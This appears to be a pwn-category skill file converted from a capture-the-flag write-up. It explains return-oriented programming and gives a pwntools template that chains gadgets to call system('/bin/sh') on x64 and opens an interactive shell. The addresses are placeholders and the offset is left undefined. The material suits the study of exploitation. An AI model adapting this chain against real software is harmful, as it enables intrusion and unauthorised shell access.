---
id: challenge-rop-return-oriented-programing-59b5ca
name: ROP - Return Oriented Programing
description: Return-Oriented Programming (ROP) is an advanced exploitation technique used to circumvent security measures like No-Execute (NX) or Data Execution Prevention (DEP). Instead of injecting and executing shellcode, an attacker leverages pieces of code already present in the binary or in loaded libraries, known as "gadgets". Each gadget typically ends with a ret instruction and performs a small operation, such as moving data between registers or performing arithmetic operations. By chaining these gadgets together, an attacker can construct a payload to perform arbitrary operations, effectively byp
category: pwn
triggers: [rop - return oriented programing, buffer_overflow, unknown, rop, return, oriented, programing]
tools: [python, pwntools]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-4b769703e74f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ROP - Return Oriented Programing

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4b769703e74f.json` (`TECH-6F6FAF5CF41F0BCA`)
**Source validation:** `imported`

## When to use

- ROP - Return Oriented Programing
- buffer_overflow
- Unknown

## Steps

### 1. **ROP Chain**

Below is an example using pwntools to set up and execute a ROP chain aiming to execute system('/bin/sh') on x64: In this example: We utilize the pop rdi; ret gadget to set RDI to the address of "/bin/sh". We directly jump to system() after setting RDI, with system()'s address in the chain. ret_gadget is used for alignment if the target environment requires it, which is more common in x64 to ensure proper stack alignment before calling functions.

```python
from pwn import *

# Assuming we have the binary's ELF and its process
binary = context.binary = ELF('your_binary_here')
p = process(binary.path)

# Find the address of the string "/bin/sh" in the binary
bin_sh_addr = next(binary.search(b'/bin/sh\x00'))

# Address of system() function (hypothetical value)
system_addr = 0xdeadbeefdeadbeef

# Gadgets (hypothetical values)
pop_rdi_gadget = 0xcafebabecafebabe  # pop rdi; ret
ret_gadget = 0xdeadbeefdeadbead     # ret gadget for alignment, if necessary

# Construct the ROP chain
rop_chain = [
    ret_gadget,        # Alignment gadget, if needed
    pop_rdi_gadget,    # pop rdi; ret
    bin_sh_addr,       # Address of "/bin/sh" string goes here, as the argument to system()
    system_addr        # Address of system(). Execution will continue here.
]

# Flatten the rop_chain for use
rop_chain = b''.join(p64(addr) for addr in rop_chain)

# Send ROP chain
## offset is the number of bytes required to reach the return address on the stack
payload = fit({offset: rop_chain})
p.sendline(payload)
p.interactive()
```

## Placeholders to review

`ROP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
